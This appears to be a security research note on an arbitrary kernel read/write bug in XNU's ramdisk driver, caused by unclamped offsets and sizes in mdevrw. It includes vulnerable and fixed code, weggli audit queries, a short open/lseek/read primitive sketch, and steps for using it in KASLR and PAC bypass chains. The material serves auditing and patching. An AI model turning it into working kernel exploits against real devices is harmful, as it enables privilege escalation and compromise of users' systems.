# XNU Ramdisk Driver: Arbitrary Kernel Read/Write via Missing Bounds Checks

XNU `memdev.c` `mdevrw` function: attacker-controlled `uio->uio_offset` added directly to ramdisk base address; `uio_resid(uio)` passed as size to `uiomove64` w/o clamping → arbitrary kernel r/w. Requires unsandboxed exec + root; primarily a stable kernel r/w primitive for larger exploit chains (KASLR bypass, PAC bypass, physical memory access).

## Indicators

- `uio_offset` used w/o validation against device boundaries before adding to buffer base
- `uio_resid` passed directly as size to `uiomove`/`uiomove64` w/o `min()` against device size
- Device node openable + read/writable via standard syscalls from target privilege context

General audit patterns:
- `uiomove`/`uiomove64` callers passing user-controlled sizes w/o clamping
- `copyin`/`copyout` where dest/src address derived from user-controlled offsets w/o validation
- `base + user_offset` arithmetic w/o bounds check that result stays within device memory region

---

## Exploitation

### 1. Vulnerable Code Pattern

```c
static int mdevrw(dev_t dev, struct uio *uio, __unused int ioflag) {
    mdata = ((addr64_t)mdev[devid].mdBase << 12) + uio->uio_offset;
    // ^^^^ attacker-controlled offset; no check stays within device bounds
    status = uiomove64(mdata, (int)uio_resid(uio), uio);
    // ^^^^ attacker-controlled size; no min() against ramdisk length
}
```

Safe vs vulnerable:
```c
// SAFE: clamp size
min_size = min(uio_resid(uio), device_size - uio->uio_offset);
status = uiomove64(mdata, min_size, uio);

// VULNERABLE: no clamping
status = uiomove64(mdata, (int)uio_resid(uio), uio);
```

### 2. Discover Vulnerable Callers via Weggli

```bash
# Find uiomove callers w/ resid-derived size arg
weggli -u -R func=uiomove -R 'resid=resid' '$func(_,_($resid),_);' ./

# Broader: all uiomove calls (filter manually for missing min() guard)
weggli -u -R func=uiomove '$func(_,_,_);' ./

# copyin/copyout w/ user-controlled sizes
weggli -u -R func=copyin '$func(_,_,_);' ./
weggli -u -R func=copyout '$func(_,_,_);' ./
```

### 3. Use as Kernel Primitive

```c
open("/dev/mdX", O_RDWR);
lseek(fd, TARGET_KERNEL_OFFSET, SEEK_SET);  // set uio_offset to target kernel addr
read(fd, output_buf, READ_SIZE);            // uiomove64 copies kernel memory to output_buf
```

- **KASLR bypass:** dump kernel text → locate kernel slide
- **PAC bypass:** stable writes enable overwriting PAC-protected ptrs or forging signed values
- **Physical memory access:** if ramdisk mapped to physical memory → r/w across entire address space

---

## Validation

**CONFIRM:** Weggli finds `uiomove` callers w/o `min()` against device bounds. Device node accessible from target privilege context.

**EXPLOIT:** Open device, seek beyond ramdisk boundary, issue `read()`/`write()`. Verify out-of-device memory accessible.

**POC:** Read kernel text at known offset from ramdisk base; verify bytes match Mach-O header magic `0xFEEDFACF` → confirms arb kernel read. Write: overwrite known benign kernel variable, observe change.

---

## Key Takeaways

- Missing bounds checks in kernel device drivers = recurring arb kernel r/w class; any driver accepting user-controlled offsets/sizes for memory ops = candidate
- Weggli semantic search on `uiomove` + `resid`-derived size directly surfaces vulnerable call sites
- Ramdisk + memory-mapped device drivers underaudited → simpler codebases, but equally powerful primitives (kernel r/w, physical memory access)
- Even root-required bugs provide stable kernel r/w primitive strengthening exploit chains (KASLR bypass, PAC bypass, kernel code exec)
- Fix: `min(uio_resid(uio), device_size - uio_offset)` + offset bounds check before memory copy
